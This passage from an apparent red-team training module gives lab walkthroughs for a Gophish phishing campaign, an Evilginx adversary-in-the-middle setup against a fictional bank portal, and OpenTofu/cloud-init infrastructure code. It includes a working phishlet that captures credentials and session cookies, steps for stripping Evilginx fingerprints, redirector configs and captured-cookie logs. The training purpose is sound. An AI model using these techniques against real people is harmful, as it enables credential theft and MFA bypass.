  RewriteRule ^.*$ "https://www.greycliffbank.htb/" [R=302,L]
</VirtualHost>
```

Enable the site, verify that the configuration is valid, and reload the `apache2` service to complete the setup.

```shell
a2ensite phish
Enabling site phish.
To activate the new configuration, you need to run:
 systemctl reload apache2
apachectl configtest
AH00558: apache2: Could not reliably determine the server's fully qualified domain name, using 127.0.1.1. Set the 'ServerName' directive globally to suppress this message
Syntax OK
systemctl reload apache2
```

As in previous sections, we will restrict incoming `80/tcp` traffic on `rti-gophish` to the redirector only:

```shell
iptables -A INPUT -p tcp --dport 80 -s 172.16.0.20 -j ACCEPT
iptables -A INPUT -p tcp --dport 80 -j DROP
iptables -L -n -v --line-numbers
Chain INPUT (policy ACCEPT 5 packets, 364 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       172.16.0.20          0.0.0.0/0            tcp dpt:80
2        0     0 DROP       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:80

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 3 packets, 360 bytes)
num   pkts bytes target     prot opt in     out     source               destination
```

You can verify that the redirector works properly by accessing the landing page with [cURL](https://curl.se/) (make sure to add `login.greyclifbank.htb` to your `/etc/hosts` file first). The `404 page not found` response comes from Gophish, which does not recognize the supplied recipient ID.

```shell
curl https://login.greyclifbank.htb -k
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>302 Found</title>
</head><body>
<h1>Found</h1>
<p>The document has moved <a href="https://www.greycliffbank.htb/">here</a>.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at login.greyclifbank.htb Port 443</address>
</body></html>

curl https://login.greyclifbank.htb?account=1234 -k
404 page not found
```

#### Campaigns

We can go ahead and configure our campaign now using everything else we set up. Keep the following details in mind:

- The `URL` field sets the base URL that `{{.URL}}` resolves to in emails, which should be the domain pointing to the redirector.
- The `Launch Date` and `Send Emails By` fields spread email delivery over time, appearing far more natural than sending identical messages within seconds of one another.

Since we only have one target in this scenario, the following configuration works fine:

![](images/module-544-040.png)

Before clicking `Launch Campaign`, use `Send Test Email` once more to check how the final email renders. Notice the `"remote resources have been blocked"` warning. Many email clients (e.g., [Outlook](https://support.microsoft.com/en-us/outlook/what-is-block-external-images-in-settings), [Thunderbird](https://support.mozilla.org/en-US/kb/remote-content-in-messages)) block remote images by default, preventing our [tracking pixel](https://www.youtube.com/watch?v=TC09ml9Fpg8) from loading. In contrast, providers such as [Gmail](https://www.suped.com/learn/email-deliverability/how-does-gmails-image-proxy-affect-email-open-tracking-and-what-could-cause-very-fast-opens) load images through proxies, which can mark an email as `opened` before the target has actually viewed it.

![](images/module-544-038.png)

#### Results

Once launched, the campaign results page shows overall statistics alongside a per-target timeline, including the browser and OS used to click the link and any submitted credentials. Results can also be exported as a CSV for reporting purposes.

![](images/module-544-039.png)

---
## Exercise

Send an email to `Howard Newton <h.newton@greycliffbank.htb>` containing a link to a fake login page, and capture his credentials. Howard is a simple man: he enters his username and password into any `<form>` that includes a username input field (`name="user"`), a password input field (`name="password"`), and a submit button.

Note that:

- It may take `up to a minute` for Howard to view and interact with your email.
- Howard `will not click the same link more than once`, so you will need to send a new email (with a fresh link) if it does not work on the first attempt.

Be sure to `send test emails` and `check HTTP/DNS logs` if anything does not work right away.


# Introduction to Evilginx
---

Traditional credential phishing, as we did in the previous section, has been losing its effectiveness for years. Many organizations now enforce `multi-factor authentication (MFA)`, so a stolen/leaked password rarely gets an attacker far. The response from attackers has been `adversary-in-the-middle (AitM)` phishing, where attackers place themselves between targets and real websites to observe and capture authentication traffic, including session tokens/cookies. In this section, we will take a look at setting up [Evilginx](https://github.com/kgretzky/evilginx2), the most popular open-source `AitM phishing framework`, and using it to gain access to a 2FA-protected portal.

#### Lab Reference

This section uses the same VMs as the previous section, plus `rti-evilginx` and `rti-gcb-portal`.

| Name | IP | Internal IP | Access | User | Password | TOTP Secret |
| -- | -- | -- | -- | -- | -- | -- |
| `rti-gophish` | DHCP | `172.16.0.50` | [Web](https://10.129.245.237:3333) | `htb-student` | `redteaminfra` | - |
| `rti-redir-http` | DHCP | `172.16.0.20` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-evilginx` | DHCP | `172.16.0.60` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-gcb-portal` | DHCP | `172.16.10.30` | [Web](https://10.129.245.242) | `htb-student` | `redteaminfra` | `LPNTIGIJQLSULZOCCUBCDW5MAZ3ON7AM` | 
| `rti-mail` | DHCP | `172.16.15.10` | [Web](https://10.129.245.239) | `htb-student@greycliffbank.htb` | `redteaminfra` | - |
| `rti-smtp` | DHCP | `172.16.25.25` | SSH | `htb-student` | `redteaminfra` | - |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` | - |

## Evilginx

![](images/module-544-041.png)

Rather than imitating a login page, `Evilginx` acts as a `reverse proxy` between targets and real websites. The process works like this:

1. The target clicks a phishing link, which points to an `attacker-controlled domain`.
2. Evilginx fetches the `real login page`, rewrites any references to the real domain so they point back at the phishing domain, and returns it to the victim.
3. The victim logs in as usual, `including completing the MFA prompt`, because they are interacting with the real website (through a proxy).
4. The real website issues a `session cookie` after successful authentication. Evilginx captures it on its way back to the victim, along with the `username and password`.
5. The attacker then `uses the session cookie to access the real website`, without needing the password or MFA code.

Evilginx's behavior is defined in [phishlets](https://help.evilginx.com/community/phishlet-format), which are [YAML](https://yaml.org/) files that describe things such as the `hostnames to proxy`, the `strings to rewrite`, the `credentials to capture`, and the `cookies which indicate a successful login`. Visitors are sent to Evilginx using `lures`, which are unique phishing URLs generated per campaign.

#### Removing IOCs and Compiling Evilginx

Like Gophish, Evilginx has some well-known fingerprints including:

- The `X-Evilginx` header, added to requests forwarded to the `real website`.
- The default `unauth_url`, which redirects unauthorized visitors to a [certain YouTube video](https://www.youtube.com/watch?v=dQw4w9WgXcQ).
- Developer mode certificates, issued by `Evilginx Super-Evil Root CA`.
- Random 8-character lure paths (e.g., `/wMDxpXcE`).

Our redirector will hide the certificate, and the `unauth_url` and lure paths are configurable. The `X-Evilginx` header, however, is sent to the website we are impersonating, and so this should be removed. SSH into `rti-evilginx`, comment out both lines that set the header, and then recompile Evilginx:

```shell
cd /opt/evilginx2
sed -i 's|req.Header.Set(p.getHomeDir(), o_host)|// &|' core/http_proxy.go
grep -n 'getHomeDir(), o_host' core/http_proxy.go
469:        // req.Header.Set(p.getHomeDir(), o_host)
669:          // req.Header.Set(p.getHomeDir(), o_host)
make
```

## Practical Demonstration

For this section, our target will be Greycliff Bank's online banking portal (`https://secure.greycliffbank.htb`). Successful authentication requires a username, password, and TOTP code. To observe the authentication flow, we have access to a demo user (`htb-student`).

![](images/module-544-042.gif)

Make sure to add the domain to your `/etc/hosts` file like so:

```shell
echo '10.129.245.242 secure.greycliffbank.htb' >> /etc/hosts
```

You can easily generate TOTP codes for `htb-student` using a tool like [oathtool](https://oath-toolkit.codeberg.page/oathtool.1.html) with the secret from the table above:

```shell
apt install oathtool
oathtool -b --totp LPNTIGIJQLSULZOCCUBCDW5MAZ3ON7AM
764761
```

#### Domain Registration

For our phishing domain, we will reuse the lookalike domain from the last section, `greyclifbank.htb`. Go ahead and add the following `A` record to the zone in [Technitium](http://10.129.245.217:5380/), pointing to the HTTP redirector:

| Name | Type | TTL | Data |
| -- | -- | -- | -- |
| `secure` | `A` | `3600` | `172.16.0.20` |

#### Phishlets

Developing a phishlet is mostly a matter of observing a normal authentication flow closely, so log in to the portal as `htb-student`, watch the traffic in your browser's developer tools (or [Burp Suite](https://portswigger.net/burp)), and note the following:

| Attribute | Description | Example |
|---|---|---|
| `Hostnames` | Which hostnames does the auth flow use? | `secure.greycliffbank.htb` |
| `Credentials` | Which POST parameters carry the username/password? | `username, password` |
| `Session Cookies` | Which authentication cookie is set once the login is complete? | `gcb_session` |

![](images/module-544-043.png)

With this information, we can write a `phishlet` for the portal. Create a file called `/opt/evilginx2/phishlets/gcb.yaml` with the following contents:

```yaml
min_ver: '3.0.0'

proxy_hosts:
 - {phish_sub: 'secure', orig_sub: 'secure', domain: 'greycliffbank.htb', session: true, is_landing: true, auto_filter: true}

sub_filters: []

auth_tokens:
 - domain: 'secure.greycliffbank.htb'
   keys: ['gcb_session']

credentials:
  username:
    key: 'username'
    search: '(.*)'
    type: 'post'
  password:
    key: 'password'
    search: '(.*)'
    type: 'post'

login:
  domain: 'secure.greycliffbank.htb'
  path: '/login'
```

The full phishlet syntax is explained in [Evilginx's documentation](https://help.evilginx.com/community/phishlet-format), but let us go through this one specifically:

- `proxy_hosts` define the (sub-)domains that Evilginx will handle for proxying traffic.
- `sub_filters` define additional search-and-replace rules to modify the proxied website's content dynamically. In our case, we do not need any, but complex websites (e.g., those that build URLs in JavaScript) do.
- `auth_tokens` define the cookies that make up an authenticated session.
- `credentials` define the POST parameters which should be captured.
- `login` defines the login page, so that lures send visitors there.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> <code>Evilginx Community</code> and <code>Evilginx Pro</code> have slightly different syntaxes. Make sure you check when looking at blog posts/documentation online.
    </p>
  </div>
</div>

#### Configuring Evilginx

By default, Evilginx obtains certificates from [Let's Encrypt](https://letsencrypt.org), but since we have no internet in our lab and our redirector handles public-facing TLS, we will run Evilginx in `developer mode`, which generates self-signed certificates instead:

```shell
./build/evilginx -p ./phishlets -developer

  ___________      __ __           __               
  \_   _____/__  _|__|  |    ____ |__| ____ ___  ___
  |    __)_\  \/ /  |  |   / __ \|  |/    \\  \/  /
  |        \\   /|  |  |__/ /_/  >  |   |  \>    < 
  /_______  / \_/ |__|____/\___  /|__|___|  /__/\_ \
          \/              /_____/         \/      \/

            - --  Community Edition  -- -

    by Kuba Gretzky (@mrgretzky)     version 3.3.0

[00:18:46] [inf] Evilginx Pro is finally out: https://evilginx.com (advanced phishing framework for red teams)
[00:18:46] [inf] Evilginx Mastery Course: https://academy.breakdev.org/evilginx-mastery (learn how to create phishlets)
[00:18:46] [inf] loading phishlets from: ./phishlets
[00:18:46] [inf] loading configuration from: /root/.evilginx
[00:18:46] [inf] blacklist mode set to: unauth
[00:18:46] [inf] unauthorized request redirection URL set to: https://www.youtube.com/watch?v=dQw4w9WgXcQ
[00:18:46] [inf] https port set to: 443
[00:18:46] [inf] dns port set to: 53
[00:18:46] [inf] autocert is now enabled
[00:18:47] [inf] blacklist: loaded 0 ip addresses and 0 ip masks
[00:18:47] [war] server domain not set! type: config domain <domain>
[00:18:47] [war] server external ip not set! type: config ipv4 external <external_ipv4_address>

+-----------+-----------+-------------+-----------+-------------+
| phishlet  |  status   | visibility  | hostname  | unauth_url  |
+-----------+-----------+-------------+-----------+-------------+
| example   | disabled  | visible     |           |             |
| gcb       | disabled  | visible     |           |             |
+-----------+-----------+-------------+-----------+-------------+
```

Within the Evilginx console, go ahead and set the `phishing domain`, the `external IP address` (HTTP redirector), and the `unauth_url`, then assign a hostname to the phishlet and enable it. Note that phishlets are named after their filename, so this assumes you saved the configuration file as `gcb.yaml`.

```shell
: config domain greyclifbank.htb
[00:19:29] [inf] server domain set to: greyclifbank.htb
[00:19:29] [war] server external ip not set! type: config ipv4 external <external_ipv4_address>

: config ipv4 external 172.16.0.20
[00:19:42] [inf] server external IP set to: 172.16.0.20

: config unauth_url https://secure.greycliffbank.htb
[00:19:49] [inf] unauthorized request redirection URL set to: https://secure.greycliffbank.htb

: phishlets hostname gcb greyclifbank.htb
[00:19:52] [inf] phishlet 'gcb' hostname set to: greyclifbank.htb
[00:19:52] [inf] disabled phishlet 'gcb'

: phishlets enable gcb
[00:19:55] [inf] enabled phishlet 'gcb'
```

Next, create a `lure` and set where victims are sent after their session has been captured. In our case, we will just send them to the real portal, where they will be logged in:

```shell
: lures create gcb
[16:07:25] [inf] created lure with ID: 0

: lures edit 0 redirect_url https://secure.greycliffbank.htb/dashboard
[16:08:11] [inf] redirect_url = 'https://secure.greycliffbank.htb/dashboard'

: lures get-url 0
https://secure.greyclifbank.htb/wMDxpXcE
```

Note that if wanted, lure paths can be configured to be more believable than eight random characters like so:

```shell
: lures edit 0 path /myaccount
[17:10:35] [inf] path = '/myaccount'

: lures get-url 0
https://secure.greyclifbank.htb/myaccount
```

#### Redirector

As with every other asset, we will place a `redirector` in front of Evilginx, to hide its IP address, self-signed certificates, and TLS fingerprint. On the redirector (`rti-redir-http`), generate a certificate for `secure.greyclifbank.htb`:

```shell
openssl req -x509 -newkey rsa:2048 -keyout /etc/ssl/private/secure.greyclifbank.htb.key -out /etc/ssl/certs/secure.greyclifbank.htb.crt -days 365 -nodes -subj "/CN=secure.greyclifbank.htb"
Generating a RSA private key
.....................................................................................................+++++
.........................................................+++++
writing new private key to '/etc/ssl/private/secure.greyclifbank.htb.key'
-----
```

Then create a new site configuration file (`/etc/apache2/sites-available/evilginx.conf`) with the following contents:

```apache
<VirtualHost *:443>
  ServerName secure.greyclifbank.htb

  ErrorLog ${APACHE_LOG_DIR}/error.log
  CustomLog ${APACHE_LOG_DIR}/access.log combined

  SSLEngine on
  SSLCertificateFile /etc/ssl/certs/secure.greyclifbank.htb.crt
  SSLCertificateKeyFile /etc/ssl/private/secure.greyclifbank.htb.key

  SSLProxyEngine on
  SSLProxyVerify none
  SSLProxyCheckPeerName off
  SSLProxyCheckPeerCN off
  SSLProxyCheckPeerExpire off

  ProxyPreserveHost on
  ProxyAddHeaders off
  RequestHeader set X-Real-IP "expr=%{REMOTE_ADDR}"
  RequestHeader set X-Forwarded-For "expr=%{REMOTE_ADDR}"

  ProxyPass / https://172.16.0.60/
  ProxyPassReverse / https://172.16.0.60/
</VirtualHost>
```

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> By default, Evilginx <code>denylists (blacklists)</code> IP addresses that request non-lure URLs. Therefore we set the <code>X-Real-IP</code> and <code>X-Forwarded-For</code> headers, because otherwise it could end up blacklisting the redirector.
    </p>
  </div>
</div>

Enable the site, verify the configuration, and reload `Apache`:

```shell
a2ensite evilginx
Enabling site evilginx.
To activate the new configuration, you need to run:
 systemctl reload apache2
apachectl configtest
AH00558: apache2: Could not reliably determine the server's fully qualified domain name, using 127.0.1.1. Set the 'ServerName' directive globally to suppress this message
Syntax OK
systemctl reload apache2
```

Finally, restrict `443/tcp` on `rti-evilginx` to the redirector with the following [iptables](https://linux.die.net/man/8/iptables) rules:

```shell
iptables -A INPUT -p tcp --dport 443 -s 172.16.0.20 -j ACCEPT
iptables -A INPUT -p tcp --dport 443 -j DROP
iptables -L -n -v --line-numbers
Chain INPUT (policy ACCEPT 6 packets, 416 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       172.16.0.20          0.0.0.0/0            tcp dpt:443
2        0     0 DROP       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:443

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 3 packets, 368 bytes)
num   pkts bytes target     prot opt in     out     source               destination
```

#### Sessions

With everything configured, we can now test it by opening the `lure URL` in a browser and logging in with the `htb-student` account. You should see `Evilginx` report the captured credentials and, once the TOTP code has been entered, the session:

```
: 2026/11/25 17:50:22 [001] WARN: Cannot handshake client secure.greycliffbank.htb remote error: tls: unknown certificate authority
[17:50:25] [imp] [0] [gcb] new visitor has arrived: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:160.0) Gecko/20100101 Firefox/160.0 (10.10.16.12)
[17:50:25] [inf] [0] [gcb] landing URL: https://secure.greyclifbank.htb/myaccount
[17:51:14] [+++] [0] Username: [htb-student]
[17:51:14] [+++] [0] Password: [redteaminfra]
[17:51:33] [+++] [0] all authorization tokens intercepted!
[17:51:33] [imp] [0] dynamic redirect to URL: https://secure.greyclifbank.htb/dashboard
[17:51:33] [imp] [0] dynamic redirect to URL: https://secure.greyclifbank.htb/dashboard
[17:51:34] [imp] [0] redirecting to URL: https://secure.greyclifbank.htb/dashboard (1)
: sessions

+-----+-----------+--------------+---------------+-----------+--------------+-------------------+
| id  | phishlet  |  username    |   password    |  tokens   |  remote ip   |       time        |
+-----+-----------+--------------+---------------+-----------+--------------+-------------------+
| 1   | gcb       | htb-student  | redteaminfra  | captured  | 10.10.16.12  | 2026-11-25 17:51  |
+-----+-----------+--------------+---------------+-----------+--------------+-------------------+

: sessions 1

 id           : 1
 phishlet     : gcb
 username     : htb-student
 password     : redteaminfra
 tokens       : captured
 landing url  : https://secure.greyclifbank.htb/myaccount
 user-agent   : Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:160.0) Gecko/20100101 Firefox/160.0
 remote ip    : 10.10.16.12
 create time  : 2026-11-25 17:50
 update time  : 2026-11-25 17:51

[ cookies ]
[{"path":"/","domain":"secure.greycliffbank.htb","expirationDate":1827165408,"value":"-OJqLt_vwN0eFuXdP2IwoFACcdvGzMHPUapHXnUiWBA","name":"gcb_session","httpOnly":true,"hostOnly":true,"secure":false,"session":false}]

(use StorageAce extension to import the cookies: https://chromewebstore.google.com/detail/storageace/cpbgcbmddckpmhfbdckeolkkhkjjmplo)
```

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> The <code>remote ip</code> should show your <code>own IP address</code> rather than the redirector.
    </p>
  </div>
</div>

The captured cookies are exported as `JSON`, and can be imported into a browser with a cookie manager extension such as [Cookie-Editor](https://cookie-editor.com/).

![](images/module-544-044.gif)

## (Optional) Integration with Gophish

`Evilginx 3.3` introduced an [official integration with Gophish](https://breakdev.org/evilginx-3-3-go-phish/), using a [fork of Gophish](https://github.com/kgretzky/gophish) maintained by Evilginx's author. The forked version allows for Gophish campaigns to use an Evilginx lure instead of a landing page, and for Gophish's dashboard to show `opens, clicks, credentials, and captured sessions` all in one place. The fork is installed on `rti-gophish` in `/opt/gophish-kgretzky`, so you only need to swap services if you want to give it a go:

```shell
systemctl stop gophish
systemctl start gophish-kgretzky
```

To link `Evilginx` and `Gophish` together, you will need to copy the `API Key` from Gophish's `Account Settings`:

![](images/module-544-045.png)

Then, in `Evilginx`, supply the Gophish `admin server URL` and `API key`, and enable `insecure` mode, since the admin server's certificate is self-signed:

```shell
: config gophish admin_url https://172.16.0.50:3333
[18:04:23] [inf] gophish admin url set to: https://172.16.0.50:3333

: config gophish api_key e53825db91414fc2beba25229f6bbef37d82c0bdf881cec064c1fc20f1a650bf
[18:05:30] [inf] gophish api key set to: e53825db91414fc2beba25229f6bbef37d82c0bdf881cec064c1fc20f1a650bf

: config gophish insecure true
[18:05:57] [inf] gophish insecure set to: true

: config gophish test
[18:06:11] [+++] gophish: connection successful
```

Now, when creating a campaign, you paste the URL from `lures get-url` instead of a landing page URL. Make sure to leave the `Lure Encryption Key` field empty since we are using `Community Edition` and not `Pro`:

![](images/module-544-046.png)

## Limitations and Detection

AitM phishing is powerful, but not unstoppable. As the technique has become very popular, many organizations have developed techniques to limit its effectiveness, including:

- `Phishing-resistant MFA`: [FIDO2 security keys](https://www.yubico.com/authentication-standards/fido2/), [passkeys](https://safety.google/safety/authentication/passkey/), and [Windows Hello for Business](https://learn.microsoft.com/en-us/windows/security/identity-protection/hello-for-business/), are all bound to the `origin of the real website`, meaning the target user will not be able to authenticate through `secure.greyclifbank.htb`.
- `Conditional Access`: Replayed cookies/tokens can fail if sign-ins are only allowed from managed devices.
- `Cloned page detection`: Defenders can embed tokens in login pages that alert when they are loaded from an unexpected domain, e.g., [CSS-based Canarytoken for Entra ID](https://help.canary.tools/hc/en-gb/articles/16921881763485-Azure-Entra-ID-Login-Token).

AitM phishing is not the only way around MFA, however. [Device code phishing](https://www.microsoft.com/en-us/security/blog/2025/02/13/storm-2372-conducts-device-code-phishing-campaign/) has become quite popular recently, for example, where attackers start a `legitimate device code sign-in` and convince targets to enter a code on the real website, handing the attacker a token, without any phishing infrastructure at all.

---
## Exercise

Use `Evilginx` to capture a session for `Jordan Mercer <j.mercer@greycliffbank.htb>` on Greycliff Bank's online banking portal. Email `Jordan` your lure URL (with or without the `Gophish integration`), then use the captured `session cookie` to log into the portal as Jordan, where you will find a flag.

Note that:
- It may take up to `two minutes` for Jordan to see your email.
- Jordan `will not click the same link more than once`, so you will have to send a new email (with a new link) if he does not fall for it the first time.

Just as last time, make sure to `send test emails`, and `check HTTP/DNS logs` if anything does not seem to be working.


# Infrastructure as Code
---

Throughout this module, we have both discussed and built various pieces of infrastructure, including `domains, redirectors, phishing servers, C2 servers, certificates, and firewall rules`. Doing all of this by hand once is important to understand how every asset works together, however, as you can imagine, doing the same thing for every engagement and everytime an asset is burned, can be both `slow and very repetitive`. It also undermines one of the core principles from the beginning of this module, which was that assets (`especially domains and redirectors`) should be `cheap to replace`. If replacing a burned redirector requires an entire afternoon of reinstalling Apache and rewriting rules, the temptation to continue using one that's only "probably" burned will be there.

In this section, we will discuss [Infrastructure as Code (IaC)](https://www.redhat.com/en/topics/automation/what-is-infrastructure-as-code-iac), which allows us to define infrastructure in configuration files and very easily spin up/tear down assets with only a few commands.

#### Tools of the Trade

In this section, we will focus on the following tools:

- [Terraform](https://developer.hashicorp.com/terraform), which is a tool/language used to build, update, and destroy infrastructure defined through files (e.g., VPSs, DNS records, firewall rules, etc.)
- [OpenTofu](https://opentofu.org/), which is a community-driven fork of `Terraform` (similar situation as [MySQL](https://www.mysql.com/)/[MariaDB](https://mariadb.org/))
- [cloud-init](https://cloud-init.io/), which is a tool/language used to automate first-boot configuration of cloud instances/VPSs

Some teams may also use a configuration management tool such as [Ansible](https://www.ansible.com/) for more complex server configuration, but for the infrastructure covered in this section, `cloud-init` will be enough.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> <code>OpenTofu</code> is an open-source fork of <code>Terraform</code>, created in 2023 after <a href="https://www.hashicorp.com/en">HashiCorp</a> changed <code>Terraform's license</code>, and is now maintained under the <a href="https://www.linuxfoundation.org/">Linux Foundation</a>. It is a drop-in replacement, meaning configurations and commands are identical. <code>OpenTofu</code> also offers some additional features that <code>Terraform</code> doesn't, including <a href="https://scalr.com/learning-center/opentofu-state-encryption-deep-dive/">client-side state encryption</a>. We will use/refer to <code>OpenTofu</code> in this section, but nearly everything applies to <code>Terraform</code> as well.
    </p>
  </div>
</div>

## Practical Demonstration

![](images/module-544-047.png)

In this section, we will look at defining the infrastructure pictured above, using [DigitalOcean](https://www.digitalocean.com/) for cloud hosting, and [Cloudflare](https://cloudflare.com/) for DNS. There is no lab for this demo, however the source code for this infrastructure is attached (`iac.zip`, attached to the 5th question), and so you are welcome to follow along with your own accounts/API keys.

Let us take a quick look at the folder/file structure within the attached ZIP file, focusing on the `infra` folder for now:

- There are five `.tf` files and one `.tfvars` file, which are `OpenTofu` configuration files.
- The `creds` folder contains [WireGuard](https://www.wireguard.com/) credentials and configurations, and an `SSH` keypair, which we will use to communicate with the VPSs. There is also a [state encryption key](https://opentofu.org/docs/language/state/encryption/), which we will get back to later.
- The `config` folder contains `cloud-config.yaml` files (as well as one template), which are configuration files used by `cloud-init` to write files, install packages, and run certain commands on first boot.

```shell
unzip iac.zip -d IaC
tree IaC
IaC
├── infra
│   ├── config
│   │   ├── c2
│   │   │   └── cloud-config.yaml
│   │   ├── redir
│   │   │   └── cloud-config.yaml.tftpl
│   │   └── vpn
│   │       └── cloud-config.yaml
│   ├── creds
│   │   ├── id_ed25519
│   │   ├── id_ed25519.pub
│   │   ├── state_encryption.key
│   │   ├── wg_operator.conf
│   │   ├── wg_operator.privkey
│   │   ├── wg_operator.pubkey
│   │   ├── wg_server.conf
│   │   ├── wg_server.privkey
│   │   └── wg_server.pubkey
│   ├── main.tf
│   ├── outputs.tf
│   ├── providers.tf
│   ├── terraform.tf
│   ├── terraform.tfvars
│   └── variables.tf
...SNIP...

13 directories, 36 files
```

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> The <code>*.tf</code> file names are <a href="https://developer.hashicorp.com/terraform/language/style">recommended names</a>, but not hard requirements. You could put everything into one file if you wanted.
    </p>
  </div>
</div>

#### Providers

[Providers](https://opentofu.org/docs/language/providers/) are plugins that let OpenTofu interact with 3rd-party vendor APIs. In our example, we use [DigitalOcean](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs) for `servers and networking`, and [Cloudflare](https://registry.terraform.io/providers/cloudflare/cloudflare/latest/docs) for `DNS`. It is [recommended](https://developer.hashicorp.com/terraform/language/style#file-names) to define providers/versions in `terraform.tf`:

```hcl
terraform {
  required_providers {
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = "~> 5"
    }
    digitalocean = {
      source  = "digitalocean/digitalocean"
      version = "~> 2.0"
    }
  }
}
```

Additional provider configuration is done in `providers.tf`, in dedicated [provider](https://developer.hashicorp.com/terraform/language/block/provider) blocks. In our case, we are passing API tokens to both Cloudflare and DigitalOcean.

```hcl
provider "cloudflare" {
  api_token = var.cloudflare_api_token
}

provider "digitalocean" {
  token = var.digitalocean_api_token
}
```

#### Variables

[Variables](https://opentofu.org/docs/language/values/variables/) are used frequently in OpenTofu configuration files, e.g., in the code block just above where we passed the API tokens. Variables are [typically](https://developer.hashicorp.com/terraform/language/style#file-names) defined in `variables.tf` like so:

```hcl
variable "cloudflare_api_token" {}
variable "digitalocean_api_token" {}
variable "digitalocean_region" {}
variable "ssh_public_key" {}
```

Variable values can be declared in a `terraform.tfvars` file, or passed as environment variables using a [TF_VAR_name](https://developer.hashicorp.com/terraform/cli/config/environment-variables#tf_var_name) syntax to keep secrets out of files entirely.

```hcl
cloudflare_api_token   = "cfut_5mAX...SNIP..."
digitalocean_api_token = "dop_v1_5401...SNIP..."
ssh_public_key         = "ssh-ed25519 AAAA...SNIP..."
digitalocean_region    = "sfo2"
```

#### Resources

[Resources](https://opentofu.org/docs/language/resources/) are the things actually created with OpenTofu, and it is [standard](https://developer.hashicorp.com/terraform/language/style#file-names) to define this all in `main.tf`. In the example below we define a DigitalOcean [VPC](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/vpc) to hold our [droplets](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/droplet) (VPSs), a [NAT gateway](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/vpc_nat_gateway) to route internet-bound traffic, an [SSH key](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/ssh_key) that will be automatically installed on droplets, a [tag](https://registry.terraform.io/providers/digitalocean/digitalocean/latest/docs/resources/tag) to identify droplets, and then our first `droplet`, which is our C2 server.

```hcl
# Private network that all droplets will be added to
resource "digitalocean_vpc" "default" {
  name     = "rti"
  region   = var.digitalocean_region
  ip_range = "10.200.0.0/24"
}

# NAT gateway
resource "digitalocean_vpc_nat_gateway" "default" {
  name   = "rti"
  type   = "PUBLIC"
  region = var.digitalocean_region
  size   = "1"
  vpcs {
    vpc_uuid        = digitalocean_vpc.default.id
    default_gateway = true
  }
  udp_timeout_seconds  = 30
  icmp_timeout_seconds = 30
  tcp_timeout_seconds  = 30
}

# SSH key that all droplets will use
resource "digitalocean_ssh_key" "default" {
  name       = "rti"
  public_key = var.ssh_public_key
}

# Tag which will be assigned to all droplets
resource "digitalocean_tag" "default" {
  name = "rti"
}

# C2 server
resource "digitalocean_droplet" "c2" {
  image             = "ubuntu-26-04-x64"
  name              = "rti-c2"
  region            = var.digitalocean_region
  size              = "s-1vcpu-1gb"
  vpc_uuid          = digitalocean_vpc.default.id
  ssh_keys          = [digitalocean_ssh_key.default.id]
  user_data         = file("${path.module}/config/c2/cloud-config.yaml")
  tags              = [digitalocean_tag.default.id]
  public_networking = false
  depends_on        = [digitalocean_vpc_nat_gateway.default]
}

...SNIP...
```

Note how the resources reference each other, e.g., the C2 server's `vpc_uuid` attribute is set to `digitalocean_vpc.default.id`, which refers to the VPC we defined earlier. When we use OpenTofu to create/update this infrastructure later, resources will be created/updated in a specific order of dependencies.

#### cloud-init

Each `droplet` we define gets a `cloud-config` file as its `user_data`, which `cloud-init` executes on first boot. In the code block below, we can see part of `config/redir/cloud-config.yaml.tftpl`, where we tell `cloud-init` to install the `apache2` package, to write a few files to disk, and to run a few commands:

```yaml
#cloud-config
package_update: true

packages:
  - apache2

write_files:
  - path: /etc/ssl/certs/rti-1.crt
    content: |
      -----BEGIN CERTIFICATE-----
      MIID...SNIP...
    owner: root:root
    permissions: "0664"
    defer: true
  - path: /etc/ssl/private/rti-1.key
    content: |
      -----BEGIN PRIVATE KEY-----
      MIIE...SNIP...
    owner: root:root
    permissions: "0600"
    defer: true
  - path: /etc/apache2/ports.conf
    content: |
      Listen 80
      Listen 443
    owner: root:root
    permissions: "0644"
    defer: true
  - path: /etc/apache2/sites-available/redir.conf
    content: |
      <VirtualHost *:80>
        ServerName rti-1.com
        Redirect permanent / https://rti-1.com/
      </VirtualHost>

      <VirtualHost *:443>
        ServerName rti-1.com
        
        ErrorLog $${APACHE_LOG_DIR}/error.log
        CustomLog $${APACHE_LOG_DIR}/access.log combined

        SSLEngine On
        SSLCertificateFile "/etc/ssl/certs/rti-1.crt"
        SSLCertificateKeyFile "/etc/ssl/private/rti-1.key"

        SSLProxyEngine On
        SSLProxyVerify none
        SSLProxyCheckPeerCN off
        SSLProxyCheckPeerName off

        RewriteEngine On
        RewriteRule ^.*$ https://${c2_ip}%%{REQUEST_URI} [P]
      </VirtualHost>
    owner: root:root
    permissions: "0644"
    defer: true

runcmd:
  - a2enmod ssl proxy proxy_http rewrite
